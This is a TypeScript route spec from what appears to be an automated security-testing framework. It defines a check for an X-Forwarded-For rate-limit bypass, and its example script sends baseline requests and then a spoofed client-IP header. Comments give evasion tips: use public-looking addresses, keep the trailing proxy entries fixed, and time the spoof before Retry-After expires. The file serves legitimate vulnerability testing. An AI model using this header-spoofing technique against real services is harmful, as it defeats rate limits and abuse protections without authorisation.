/** The `xff_ratelimit_bypass` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`). */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteCanSettle } from '../oracle-module-contract.ts'

export const spec: RouteRow = {
  isolation: { kind: 'plant_scoped' },
  nonAuthz: false,
  effectPlane: 'state',
  proofFamily: 'usage_limit',
  anonControlPolicy: 'none',
  preProbeIntent: 'none',
  menuRank: 240,
  personas: 'any',
  route: ['xff_ratelimit_bypass', 'missing_authentication', 'auth_bypass'],
  summary: 'A rotated client-IP header resets the rate limit.',
  modes: [
    {
      spec: 'xff_ratelimit_bypass xff_bypass | +witness | baseline > spoofed > spoofedFollowUp postSpoofControl',
      ex: `const proxies = '198.51.99.1, 198.51.99.2, 198.51.99.3'
const search = ip => () => a.fetch('/fixture-a/search', { headers: { 'X-Forwarded-For': \`\${ip}, \${proxies}\` } })
// Use ordinary public addresses: many apps treat private and documentation ranges as trusted proxies and skip them.
// Keep those last three addresses the same on every arm and change only the first. An app may rightly trust the
// nearest few proxies, or any private peer such as this lab; a bypass must come from an address further left.
// A page that issues a cookie or CSRF token first? Fetch it before the first arm, outside every named control: the
// anonymous arms then all send the cookies held at the first arm, even when each response sets new ones.
// One request per call: each repeat of a named slot adds its own request.
// Three baselines are enough when answers carry RateLimit-Limit and RateLimit-Remaining (or X-RateLimit-*). With only
// 429s to go by, send baselines until the same passing status turns into 429 at least twice in a row, then spoof
// before the Retry-After or reset time on those 429s runs out.
for (let i = 0; i < 3; i++) await kovo.control('baseline', search('198.51.98.7'))
await kovo.control('spoofed', search('198.51.98.8'))
await kovo.control('spoofedFollowUp', search('198.51.98.8'))
await kovo.control('postSpoofControl', search('198.51.98.7'))`,
    },
  ],
}

/** Universal `kovo-run --prove` candidate (auto): a bound `spoofed` arm (the broker-attested egress differential). */
export const canSettle: RouteCanSettle = f => f.boundSlots.has('spoofed')
